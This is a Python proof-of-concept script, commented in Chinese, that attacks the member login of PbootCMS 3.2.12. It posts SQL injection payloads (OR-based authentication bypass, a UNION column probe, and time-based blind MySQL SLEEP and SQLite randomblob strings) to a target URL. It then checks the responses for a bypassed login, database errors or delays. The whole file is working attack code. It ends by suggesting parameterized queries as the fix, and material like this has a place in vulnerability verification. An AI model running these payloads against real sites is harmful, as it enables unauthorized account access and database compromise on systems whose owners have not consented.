"""
PbootCMS 3.2.12 - 前台会员登录SQL注入 PoC
VULN-01: SQL Injection in Member Login

用法:
    python poc_sqli_login.py --url http://localhost/PbootCMS-3.2.12

前提:
    - 目标站点已开启会员登录功能 (login_status != 0)
    - 数据库中至少存在一个会员账号
    - 如开启了验证码，需先获取有效验证码 (加 --no-captcha 跳过)
"""

import argparse
import requests
import sys
import re
from urllib.parse import urljoin


def banner():
    print("=" * 60)
    print(" PbootCMS 3.2.12 SQLi PoC - Member Login Bypass")
    print(" VULN-01 | CVSSv3: 9.8 | CRITICAL")
    print("=" * 60)


def get_session_and_checkcode(base_url, session):
    """访问登录页获取session和formcheck"""
    login_page_url = urljoin(base_url, "/member/login")
    try:
        resp = session.get(login_page_url, timeout=10)
        if resp.status_code != 200:
            print(f"[!] 登录页访问失败, HTTP {resp.status_code}")
            return None
        print(f"[+] 登录页访问成功, HTTP {resp.status_code}")
        return True
    except requests.exceptions.RequestException as e:
        print(f"[!] 连接失败: {e}")
        return None


def test_sqli_auth_bypass(base_url, session, no_captcha=False):
    """测试SQL注入认证绕过"""
    login_url = urljoin(base_url, "/member/login")

    payloads = [
        # Payload 1: 经典OR注入 + 注释
        {
            "name": "OR-based with comment",
            "username": "admin' OR '1'='1' -- ",
            "password": "anything",
        },
        # Payload 2: 使用OR 1=1（无注释）
        {
            "name": "OR-based without comment",
            "username": "' OR '1'='1",
            "password": "anything",
        },
        # Payload 3: UNION-based (探测列数)
        {
            "name": "UNION column count probe",
            "username": "' UNION SELECT 1,1,1,1,1,1,1,1,1,1,1 -- ",
            "password": "anything",
        },
    ]

    print("\n[*] 开始测试SQL注入认证绕过...")
    print("-" * 50)

    for i, payload in enumerate(payloads, 1):
        print(f"\n[*] Payload #{i}: {payload['name']}")
        print(f"    username = {payload['username']}")

        data = {
            "username": payload["username"],
            "password": payload["password"],
        }

        if no_captcha:
            data["checkcode"] = ""
        else:
            data["checkcode"] = "test"

        try:
            resp = session.post(login_url, data=data, timeout=10, allow_redirects=False)

            print(f"    HTTP状态码: {resp.status_code}")
            print(f"    响应长度: {len(resp.text)}")

            # 检查是否登录成功的标志
            success_indicators = [
                "登录成功",
                "ucenter",
                "member/ucenter",
                "pboot_uid",
            ]
            fail_indicators = [
                "用户账号不存在",
                "密码错误",
                "验证码",
                "不能为空",
            ]

            response_text = resp.text

            is_success = any(ind in response_text for ind in success_indicators)
            is_fail = any(ind in response_text for ind in fail_indicators)
            is_redirect = resp.status_code in (301, 302, 303)

            if is_redirect:
                location = resp.headers.get("Location", "")
                print(f"    重定向到: {location}")
                if "ucenter" in location or "member" in location:
                    is_success = True

            if is_success and not is_fail:
                print(f"\n    [!!!] SQL注入成功! 认证已绕过!")
                print(f"    [!!!] 漏洞确认: VULN-01 存在")
                return True
            elif is_fail:
                reason = [ind for ind in fail_indicators if ind in response_text]
                print(f"    [-] 登录失败: {reason}")
            else:
                print(f"    [?] 响应需要人工分析")
                # 打印响应片段
                snippet = response_text[:500].replace("\n", " ")
                print(f"    响应片段: {snippet}")

            # 检查是否出现SQL错误信息（也是注入证据）
            sql_errors = [
                "SQL syntax",
                "mysql_",
                "sqlite3",
                "SQLSTATE",
                "syntax error",
                "unrecognized token",
                "near \"",
            ]
            for err in sql_errors:
                if err.lower() in response_text.lower():
                    print(f"\n    [!!!] 检测到SQL错误信息: '{err}'")
                    print(f"    [!!!] 确认SQL注入漏洞存在 (报错型)")
                    return True

        except requests.exceptions.RequestException as e:
            print(f"    [!] 请求异常: {e}")

    return False


def test_sqli_data_extraction(base_url, session):
    """测试基于时间的盲注（低侵入性验证）"""
    login_url = urljoin(base_url, "/member/login")

    print("\n[*] 测试时间盲注 (低侵入性)...")
    print("-" * 50)

    # SQLite: ' OR (SELECT CASE WHEN 1=1 THEN ... END) -- 
    # MySQL:  ' OR IF(1=1, SLEEP(3), 0) -- 
    time_payloads = {
        "MySQL SLEEP": "admin' OR IF(1=1, SLEEP(3), 0) -- ",
        "SQLite randomblob": "admin' OR randomblob(100000000) -- ",
    }

    import time

    for name, payload in time_payloads.items():
        print(f"\n[*] 测试: {name}")
        data = {
            "username": payload,
            "password": "test",
            "checkcode": "",
        }

        start = time.time()
        try:
            resp = session.post(login_url, data=data, timeout=15)
            elapsed = time.time() - start
            print(f"    响应时间: {elapsed:.2f}s")

            if elapsed > 2.5:
                print(f"    [!!!] 响应明显延迟! 时间盲注可能存在")
                return True
        except requests.exceptions.Timeout:
            elapsed = time.time() - start
            print(f"    [!!!] 请求超时 ({elapsed:.2f}s)! 时间盲注确认")
            return True
        except requests.exceptions.RequestException as e:
            print(f"    [!] 异常: {e}")

    return False


def main():
    banner()

    parser = argparse.ArgumentParser(description="PbootCMS SQLi PoC")
    parser.add_argument("--url", required=True, help="目标URL, 如 http://localhost/PbootCMS")
    parser.add_argument("--no-captcha", action="store_true", help="目标未开启验证码")
    parser.add_argument("--time-based", action="store_true", help="额外测试时间盲注")
    args = parser.parse_args()

    base_url = args.url.rstrip("/")
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "text/html,application/xhtml+xml",
    })

    print(f"\n[*] 目标: {base_url}")

    # Step 1: 获取session
    if not get_session_and_checkcode(base_url, session):
        print("[!] 无法连接目标, 退出")
        sys.exit(1)

    # Step 2: 测试认证绕过
    result1 = test_sqli_auth_bypass(base_url, session, args.no_captcha)

    # Step 3: 可选的时间盲注测试
    result2 = False
    if args.time_based:
        result2 = test_sqli_data_extraction(base_url, session)

    # 结论
    print("\n" + "=" * 60)
    if result1 or result2:
        print(" [VULNERABLE] SQL注入漏洞确认存在!")
        print(" 风险等级: CRITICAL (CVSSv3: 9.8)")
        print(" 建议: 立即使用参数化查询修复")
    else:
        print(" [INCONCLUSIVE] 未能自动确认漏洞")
        print(" 可能原因: 验证码阻断 / 网络问题 / 已修复")
        print(" 建议: 人工复核代码中的SQL拼接")
    print("=" * 60)


if __name__ == "__main__":
    main()
